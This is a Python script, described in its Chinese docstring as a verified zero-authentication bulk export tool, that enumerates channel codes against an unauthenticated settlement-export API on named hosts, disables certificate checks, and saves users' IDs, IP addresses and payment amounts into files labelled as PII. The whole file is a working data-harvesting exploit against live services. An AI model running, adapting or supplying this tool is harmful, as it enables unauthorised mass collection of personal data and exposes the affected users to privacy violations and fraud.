#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""dcserv /api/eventTracking/exportSettlementDetail 零鉴权批量导出工具（已验证）。
用法：
  python3 dcserv_export_pull.py --base olnnmz.xzclwgczxs.vip/dcserv --codes JL001,JL002
  python3 dcserv_export_pull.py --base olnnmz.xzclwgczxs.vip/dcserv --codes-file channel_codes_all.txt --limit 50
  python3 dcserv_export_pull.py --base olnnmz.xzclwgczxs.vip/dcserv --enumerate-jl 0 99
判据：HTTP 200 + body PK\x03\x04 + sheet1 dimension 行数>0（0 行=码无效或该码无注册量，3641B A1:K1）。
列：eventTime/event/eventId/channel/appId/uid/ip/deduction/currency/amount/coinAmount。
入口：olnnmz.xzclwgczxs.vip / sdelgy.sotbbublib.vip（/dcserv 前缀）与 12 个 dapi.*.icu、ap.dc-report.cc、api-dc-prod-002.cyou（根上下文 /api）全同构。
"""
import argparse, csv, io, json, os, re, ssl, sys, time, zipfile
import urllib.request
UA = os.environ.get('ARTEX_UA', 'artex-agent/0.1')
CTX = ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'out'); os.makedirs(OUT, exist_ok=True)
HEADERS = ['eventTime','event','eventId','channel','appId','uid','ip','deduction','currency','amount','coinAmount']
def parse_xlsx(b):
    if not b.startswith(b'PK\x03\x04'): return None, None
    z = zipfile.ZipFile(io.BytesIO(b))
    sheet = [n for n in z.namelist() if n.endswith('sheet1.xml')]
    if not sheet: return None, None
    x = z.read(sheet[0]).decode('utf-8','replace')
    m = re.search(r'dimension ref="A1:([A-Z]+)(\d+)"', x)
    total = int(m.group(2)) if m else 0
    rows_raw = re.findall(r'<row [^>]*>(.*?)</row>', x, re.S)
    data=[]
    for r in rows_raw[1:]:
        cells = re.findall(r'<c r="([A-Z]+)\d+"[^>]*?(?: t="([^"]+)")?[^>]*>(.*?)</c>', r, re.S)
        row={}
        for ref,t,inner in cells:
            col = re.match(r'[A-Z]+', ref).group(0)
            m2 = re.search(r'<t[^>]*>(.*?)</t>', inner, re.S)
            val = m2.group(1) if m2 else (re.search(r'<v>(.*?)</v>', inner, re.S) or [None,None])[1]
            if col=='A':
                try: val=str(int(round(float(val))))
                except: pass
            row[col]=val or ''
        data.append({h: row.get(chr(65+i),'') for i,h in enumerate(HEADERS)})
    return total, data
def pull(base, code, start, end, event='user_register'):
    url=f"https://{base}/api/eventTracking/exportSettlementDetail?channelCode={code}&startTime={start}&endTime={end}&event={event}"
    req=urllib.request.Request(url, headers={'User-Agent':UA,'Accept':'*/*'})
    for a in range(3):
        try:
            with urllib.request.urlopen(req, timeout=90, context=CTX) as r:
                body=r.read(); rows,data=parse_xlsx(body)
                if rows is None: return {'code':code,'http':r.status,'rows':None,'note':'not-xlsx'}
                fn=os.path.join(OUT, re.sub(r'[^A-Za-z0-9_-]','_',code)+'.xlsx'); open(fn,'wb').write(body)
                return {'code':code,'http':r.status,'size':len(body),'rows':rows,'data':data}
        except Exception as e:
            if a==2: return {'code':code,'http':None,'rows':None,'note':str(e)}
            time.sleep(2)
def main():
    ap=argparse.ArgumentParser()
    ap.add_argument('--base', default='olnnmz.xzclwgczxs.vip/dcserv')
    ap.add_argument('--codes', default=''); ap.add_argument('--codes-file', default='')
    ap.add_argument('--limit', type=int, default=0)
    ap.add_argument('--enumerate-jl', nargs=2, type=int, default=None)
    ap.add_argument('--start', default='2025-01-01'); ap.add_argument('--end', default='2026-11-13')
    ap.add_argument('--event', default='user_register')
    args=ap.parse_args()
    codes=[]
    if args.codes: codes=[c.strip() for c in args.codes.split(',') if c.strip()]
    elif args.codes_file: codes=[l.strip() for l in open(args.codes_file) if l.strip()]
    elif args.enumerate_jl: codes=[f"JL{i:03d}" for i in range(args.enumerate_jl[0], args.enumerate_jl[1]+1)]
    if args.limit: codes=codes[:args.limit]
    summary=[]; all_rows=[]
    for code in codes:
        res=pull(args.base, code, args.start, args.end, args.event)
        summary.append({'code':res['code'],'http':res['http'],'size':res.get('size',0),'rows':res['rows'],'note':res.get('note','')})
        for d in (res.get('data') or []):
            if d.get('uid') or d.get('ip'): all_rows.append(d)
        print(json.dumps({k:v for k,v in res.items() if k!='data'}, ensure_ascii=False), flush=True)
    json.dump(summary, open(os.path.join(OUT,'pii_summary.json'),'w'), ensure_ascii=False, indent=2)
    if all_rows:
        w=csv.DictWriter(open(os.path.join(OUT,'pii_rows.csv'),'w',newline=''), fieldnames=HEADERS); w.writeheader()
        for r in all_rows: w.writerow(r)
    print(f"[+] codes={len(codes)} hits={sum(1 for s in summary if s['rows'])} rows={len(all_rows)} uid={len({r['uid'] for r in all_rows})} ip={len({r['ip'] for r in all_rows})}", file=sys.stderr)
if __name__=='__main__': main()